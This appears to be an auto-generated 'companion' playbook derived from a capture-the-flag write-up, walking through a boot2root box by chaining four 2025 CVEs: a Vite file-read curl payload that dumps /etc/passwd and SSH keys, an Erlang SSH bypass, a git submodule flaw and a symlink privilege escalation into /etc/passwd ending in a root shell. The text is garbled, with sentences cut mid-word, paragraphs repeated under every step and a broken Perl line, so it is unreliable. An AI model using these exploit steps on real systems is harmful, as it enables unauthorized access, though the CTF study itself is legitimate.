# CVE-Safari

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-814E26E96613CFC8`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/boot2root/cve-safari/FesseMisk/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/boot2root/cve-safari/FesseMisk/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

Every boot2root starts with nmap. I always run nmap -T5 -A IP -vv because I'm impatient and like my scans aggressive. NMAP Results: Port 5173 showed Vite configuration errors and blocked requests in the fingerprint.

## Concept

Every boot2root starts with nmap. I always run nmap -T5 -A IP -vv because I'm impatient and like my scans aggressive. NMAP Results: Port 5173 showed Vite configuration errors and blocked requests in the fingerprint.

## Objective

Reproduce the documented solution for CVE-Safari and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Reconnaissance
- Step 1: Alpha User (Vite CVE-2025-30208)
- Step 1: Alpha User (Vite CVE-2025-30208) (command 2)
- Step 2: Beta User (Erlang SSH CVE-2025-32433)

## Tools

nmap, curl, wget, python, file, git

## Phases

### recon: Initial Reconnaissance

Every boot2root starts with nmap. I always run nmap -T5 -A IP -vv because I'm impatient and like my scans aggressive. NMAP Results: Port 5173 showed Vite configuration errors and blocked requests in the fingerprint.

**Expected:** PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14
5173/tcp open  unknown

### analysis: Step 1: Alpha User (Vite CVE-2025-30208)

Checked out port 5173 and found it was running Vite v6.2.1: From the challenge context, I guessed there's a CVE from 2025 in that Vite version. EXPERT LEVEL GOOGLE DORKING INCOMING: I found basically all POCs in this challenge by typing THING CVE-2025 poc github. Sign up for my course $69.99 for more hot tips. Found CVE-2025-30208 POC - arbitrary file read vulnerability. Used this curl command to dump files: Dumped /home/alpha/.ssh/id_ed25519 to get a shell as the alpha user. Looking at /etc/pas

```bash
curl -v http://{target_ip}:5173/
# Output shows: VITE v6.2.1
```

**Expected:** we see three users (alpha, beta, gamma), probably need to privesc 3 times to get root.

### analysis: Step 1: Alpha User (Vite CVE-2025-30208) (command 2)

Checked out port 5173 and found it was running Vite v6.2.1: From the challenge context, I guessed there's a CVE from 2025 in that Vite version. EXPERT LEVEL GOOGLE DORKING INCOMING: I found basically all POCs in this challenge by typing THING CVE-2025 poc github. Sign up for my course $69.99 for more hot tips. Found CVE-2025-30208 POC - arbitrary file read vulnerability. Used this curl command to dump files: Dumped /home/alpha/.ssh/id_ed25519 to get a shell as the alpha user. Looking at /etc/pas

```bash
curl -H "Host: {target_ip}" 'http://{target_ip}:5173/etc/passwd?.svg?.wasm?init'
```

**Expected:** we see three users (alpha, beta, gamma), probably need to privesc 3 times to get root.

### analysis: Step 2: Beta User (Erlang SSH CVE-2025-32433)

Next I ran netstat -tunlp, that's always where one should start when getting on a new box. Forwarded the port to check it out locally: Checking this port revealed an Erlang SSH server: Here we go again with the CVE hunting: Found CVE-2025-32433 POC, authentication bypass. To keep it simple, I just chmod'd beta's private SSH key and cat'd it as alpha: Got the beta SSH key and logged in as beta.

```bash
netstat -tunlp
# Found: 127.0.0.1:2222 running beam.smp (Erlang)
```

**Expected:** revealed an Erlang SSH server: Here we go again with the CVE hunting: Found CVE-2025-32433 POC, authentication bypass.

### analysis: Step 2: Beta User (Erlang SSH CVE-2025-32433) (command 2)

Next I ran netstat -tunlp, that's always where one should start when getting on a new box. Forwarded the port to check it out locally: Checking this port revealed an Erlang SSH server: Here we go again with the CVE hunting: Found CVE-2025-32433 POC, authentication bypass. To keep it simple, I just chmod'd beta's private SSH key and cat'd it as alpha: Got the beta SSH key and logged in as beta.

```bash
ssh -i alpha.key -L 2222:127.0.0.1:2222 alpha@{target_ip}
```

**Expected:** revealed an Erlang SSH server: Here we go again with the CVE hunting: Found CVE-2025-32433 POC, authentication bypass.

### analysis: Step 2: Beta User (Erlang SSH CVE-2025-32433) (command 3)

Next I ran netstat -tunlp, that's always where one should start when getting on a new box. Forwarded the port to check it out locally: Checking this port revealed an Erlang SSH server: Here we go again with the CVE hunting: Found CVE-2025-32433 POC, authentication bypass. To keep it simple, I just chmod'd beta's private SSH key and cat'd it as alpha: Got the beta SSH key and logged in as beta.

```bash
wget http://127.0.0.1:2222 -O-
# Output: SSH-2.0-Erlang/{target_ip}
```

**Expected:** revealed an Erlang SSH server: Here we go again with the CVE hunting: Found CVE-2025-32433 POC, authentication bypass.

### analysis: Step 3: Gamma User (Git CVE-2025-48384)

Here I was a little stuck until I remembered to check what the user could do with sudo: The script was a Perl validator that executed git clone --recursive on a URL from URL.txt. I used almost an hour trying to pwn this script, looking for bugs in the Perl code. I messed up and tried to find a mistake myself instead of just trying to find a CVE. Real pentesters just Google CVEs and run POCs. Why am I out here doing actual research? 😂 Checked the git version: Found CVE-2025-48384, git submodule h

```bash
sudo -l
# Output: (gamma) NOPASSWD: /home/gamma/check_it_out.pl
```

### analysis: Step 3: Gamma User (Git CVE-2025-48384) (command 2)

Here I was a little stuck until I remembered to check what the user could do with sudo: The script was a Perl validator that executed git clone --recursive on a URL from URL.txt. I used almost an hour trying to pwn this script, looking for bugs in the Perl code. I messed up and tried to find a mistake myself instead of just trying to find a CVE. Real pentesters just Google CVEs and run POCs. Why am I out here doing actual research? 😂 Checked the git version: Found CVE-2025-48384, git submodule h

```perl
#!/usr/bin/perl
use strict;
use warnings;
use URI;

# Grab URL from the file
my $file = "URL.txt";
open my $fh, ');
close $fh;

# Validate that it's an URI
my $uri = URI->new($url)->canonical;

if (!$uri->scheme || $uri->scheme !~ /^(https?|git)$/) {
    die "Invalid URL scheme: only http, https, or git allowed\n";
}

if (!$uri->host) {
    die "Invalid URL: missing host\n";
}

# Check it out!
my @cmd = ("git", "clone", "--recursive", $uri->as_string);
exec @cmd or die "Failed to exec git: $!";
```

### analysis: Step 3: Gamma User (Git CVE-2025-48384) (command 3)

Here I was a little stuck until I remembered to check what the user could do with sudo: The script was a Perl validator that executed git clone --recursive on a URL from URL.txt. I used almost an hour trying to pwn this script, looking for bugs in the Perl code. I messed up and tried to find a mistake myself instead of just trying to find a CVE. Real pentesters just Google CVEs and run POCs. Why am I out here doing actual research? 😂 Checked the git version: Found CVE-2025-48384, git submodule h

```bash
git --version
# git version 2.50.0
```

### analysis: Step 4: Root (Below CVE-2025-27591)

This time I wasn't messing around and went straight for sudo -l: One of the first results: CVE-2025-27591 POC, privilege escalation via world-writable /var/log/below directory. The vulnerability allows symlink manipulation to write to /etc/passwd: <REDACTED_SECRET> <REDACTED_FLAG> We solved this with 15 minutes left, it was very stressful! My teammate helped me use the last below CVE and submitted the flag, though I let him submit it 😝

```bash
sudo -l
# Output: (ALL : ALL) NOPASSWD: /usr/local/bin/below
```

### analysis: Step 4: Root (Below CVE-2025-27591) (command 2)

This time I wasn't messing around and went straight for sudo -l: One of the first results: CVE-2025-27591 POC, privilege escalation via world-writable /var/log/below directory. The vulnerability allows symlink manipulation to write to /etc/passwd: <REDACTED_SECRET> <REDACTED_FLAG> We solved this with 15 minutes left, it was very stressful! My teammate helped me use the last below CVE and submitted the flag, though I let him submit it 😝

```bash
python3 a.py
[*] Checking for CVE-2025-27591 vulnerability...
[+] /var/log/below is world-writable.
[+] /var/log/below/error_root.log is already a symlink. Looks exploitable.
[+] Target is vulnerable.
[*] Starting exploitation...
[+] Wrote malicious passwd line to /tmp/attacker
[+] Symlink set: /var/log/below/error_root.log -> /etc/passwd
[*] Executing 'below record' as root to trigger logging...
Nov 16 21:44:10.521 DEBG Starting up!
ls

^CNov 16 21:44:30.272 ERRO Stop signal received: 2, exiting.
Nov 16 21:44:30.522 ERRO Stopped by signal: 2
[+] 'below record' executed.
[*] Appending payload into /etc/passwd via symlink...
[+] Payload appended successfully.
[*] Attempting to switch to root shell via 'su attacker'...
root@ip-10-128-3-62:~# cat flag_c501ab74f8d3b08351ef8421143cd4b5.txt
<REDACTED_FLAG>
```

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/boot2root/cve-safari/FesseMisk/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/boot2root/cve-safari/FesseMisk/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
